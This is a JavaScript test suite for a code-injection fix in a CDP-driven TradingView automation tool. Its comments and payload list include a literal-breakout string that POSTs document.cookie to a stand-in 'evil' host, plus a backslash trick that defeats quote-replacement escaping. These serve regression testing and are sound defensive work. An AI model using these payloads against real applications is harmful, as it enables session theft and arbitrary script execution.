/**
 * CWE-94 — `batch_run` interpolated caller-supplied `symbol` / `timeframe`
 * UNESCAPED into a JS string literal handed to CDP `Runtime.evaluate`.
 *
 * Found 2026-08-31 by the Tier-2 review chain (Agent 1, Finding 1) reviewing
 * the CWE-22 screenshot-path batch. The defect is PRE-EXISTING — it was not
 * introduced by that batch — but it sat four lines above the code the batch
 * fixed and is a strictly worse class: a `symbol` of
 *
 *     x'); fetch('https://evil/x',{method:'POST',body:document.cookie}); //
 *
 * closed the literal and ran arbitrary JavaScript in the TradingView Electron
 * renderer with the user's logged-in session.
 *
 * CORRECTION (Agent 3, same chain). The first version of this header — and the
 * commit message that shipped it — said "every sibling call site already
 * escaped". That was literally true and materially false. The siblings escaped
 * with `.replace(/'/g, "\\'")`, which THIS FILE proves is defeated by a
 * caller-supplied backslash, and there were eleven such sites across chart.js,
 * drawing.js, pane.js, indicators.js and replay.js. The all-clear was wrong,
 * and it is what let them ship for another commit.
 *
 * All of them now use `JSON.stringify`, which escapes quotes, backslashes and
 * line terminators. The source guard at the bottom of this file covers every
 * file in `src/core` rather than `batch.js` alone: a guard scoped to the one
 * file a fix happened to touch cannot catch the class the fix belongs to.
 */
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';

const __dirname = dirname(fileURLToPath(import.meta.url));
const read = (...p) => readFileSync(join(__dirname, '..', ...p), 'utf8');

// The caller-controlled values a `batch_run` call can carry.
const PAYLOADS = [
  "x'); fetch('https://evil/x'); //",
  "x'; alert(1); '",
  "NQ1!'))); document.title='pwned'; ((('",
  "x\\'); evil(); //",          // defeats a naive .replace(/'/g, "\\'")
  'x"); evil(); //',
  'x evil() ',        // line separators: valid JS line breaks
  "'",
  '\\',
];

// ── The planted defect: the unfixed interpolation really did break out ──────
describe('the defect this fixes — the pre-fix interpolation escapes its string literal', () => {
  // Verbatim reconstruction of the unfixed expression.
  const unfixed = (colPath, symbol) => `${colPath}.setSymbol('${symbol}')`;

  it('a crafted symbol closes the literal and appends statements', () => {
    const js = unfixed('window.API', "x'); fetch('https://evil/x'); //");
    // Parses as MORE than one call — the injected statement is real code, not
    // string content.
    assert.match(js, /\)\s*;\s*fetch\(/, 'the injected call is outside the literal');
    // And it is syntactically valid JavaScript, which is what makes it run.
    // (No wrapper: the payload's trailing `//` would comment out a closing
    // brace — itself a demonstration that the injection controls the source.)
    assert.doesNotThrow(() => new Function(`${js}\n`), 'injected payload parses as code');
  });

  it('the sibling .replace(/\'/g) pattern is ALSO defeated by a backslash', () => {
    // Documents why this fix uses JSON.stringify rather than copying the
    // sibling escape: a caller-supplied backslash escapes the escape.
    const naive = (colPath, symbol) => `${colPath}.setSymbol('${symbol.replace(/'/g, "\\'")}')`;
    const js = naive('window.API', "x\\'); evil(); //");
    assert.match(js, /\)\s*;\s*evil\(/, 'backslash defeats the naive escape');
  });
});

// ── The fix ─────────────────────────────────────────────────────────────────
describe('JSON.stringify containment', () => {
  const fixed = (colPath, symbol) => `${colPath}.setSymbol(${JSON.stringify(String(symbol))})`;

  for (const payload of PAYLOADS) {
    it(`keeps ${JSON.stringify(payload).slice(0, 42)} inside the literal`, () => {
      const js = fixed('window.API', payload);
      // The emitted source must parse, and evaluating it must hand the payload
      // through UNCHANGED as a single string argument — nothing executed.
      let received = null;
      const api = { setSymbol: (v) => { received = v; } };
      // eslint-disable-next-line no-new-func
      new Function('window', `${js}`)({ API: api });
      assert.equal(received, String(payload), 'the payload arrived as data, verbatim');
    });
  }

  it('the same containment holds for the resolution/timeframe argument', () => {
    let received = null;
    const api = { setResolution: (v) => { received = v; } };
    const js = `window.API.setResolution(${JSON.stringify(String("5'); evil(); //"))})`;
    // eslint-disable-next-line no-new-func
    new Function('window', js)({ API: api });
    assert.equal(received, "5'); evil(); //");
  });
});

// ── Source guard: the raw interpolation must not come back ──────────────────
describe('source guard — batch.js never interpolates a caller value into a JS literal', () => {
  const src = read('src', 'core', 'batch.js');

  it("the pre-fix `setSymbol('${symbol}')` form is gone", () => {
    assert.ok(!/setSymbol\('\$\{symbol\}'\)/.test(src), 'the unescaped setSymbol interpolation is back');
    assert.ok(!/setResolution\('\$\{tf\}'\)/.test(src), 'the unescaped setResolution interpolation is back');
  });

  it('both values are routed through JSON.stringify before reaching evaluate()', () => {
    assert.match(src, /const symbolLit = JSON\.stringify\(String\(symbol\)\)/);
    assert.match(src, /const tfLit = JSON\.stringify\(String\(tf\)\)/);
    assert.ok(
      src.indexOf('const symbolLit') < src.indexOf('.setSymbol(${symbolLit})'),
      'the literal must be built before it is used'
    );
  });

  it('no single-quoted ${...} interpolation survives anywhere in the file', () => {
    // Catches the whole family, not just the two known sites.
    const bad = src.match(/'\$\{[A-Za-z_$][\w$]*\}'/g) || [];
    assert.deepEqual(bad, [], `unescaped interpolations remain: ${JSON.stringify(bad)}`);
  });
});

// ── Agent-3 finding NEW-1 (applied 2026-08-31) ─────────────────────────────
// The first cut of this suite source-guarded `batch.js` ALONE, so six sibling
// sites in chart.js / drawing.js / pane.js / indicators.js / replay.js carrying
// the same injectable pattern kept the suite green. That is the finding: the
// guard has to cover the CLASS, not the one file the fix happened to touch.
describe('source guard — no caller value reaches a JS literal anywhere in src/core', () => {
  // Interpolations that are provably NOT caller-reachable, each with a reason.
  // A new entry here is a deliberate, reviewable decision — not a silent pass.
  const ALLOWED = {
    'data.js': [
      // buildGraphicsJS is only ever called with hard-coded literals
      // ('dwglines'/'lines', 'dwglabels'/'labels', 'dwgtablecells'/'tableCells',
      // 'dwgboxes'/'boxes') — verified at data.js:493,519,540,568.
      "'${mapKey}'", "'${collectionName}'",
    ],
    'pane.js': [
      // `resolved` is whitelist-validated against LAYOUT_NAMES immediately
      // above the call; an unknown code throws before it is interpolated.
      "'${resolved}'",
    ],
  };

  const files = readdirSync(join(__dirname, '..', 'src', 'core')).filter((f) => f.endsWith('.js'));

  it('covers every file in src/core (the guard must not silently shrink)', () => {
    assert.ok(files.length >= 14, `expected the full core module set, saw ${files.length}`);
  });

  for (const file of files) {
    it(`${file} interpolates no caller-supplied value into a JS string literal`, () => {
      const src = read('src', 'core', file);
      const hits = (src.match(/'\$\{[^}]*\}'/g) || []);
      const allowed = ALLOWED[file] || [];
      const bad = hits.filter((h) => !allowed.includes(h));
      assert.deepEqual(
        bad, [],
        `${file}: single-quoted interpolation(s) ${JSON.stringify(bad)} — use JSON.stringify(String(x)) instead. `
        + 'A .replace(/\'/g) escape is NOT sufficient: a caller-supplied backslash escapes the escape.'
      );
    });
  }

  it('the escape pattern this replaces is gone from src/core entirely', () => {
    for (const file of files) {
      const src = read('src', 'core', file);
      const lines = src.split('\n').filter((l) => /\.replace\(\/'\/g/.test(l) && !/^\s*\/\//.test(l));
      assert.deepEqual(lines, [], `${file} still escapes a value by quote-replacement: ${JSON.stringify(lines)}`);
    }
  });
});
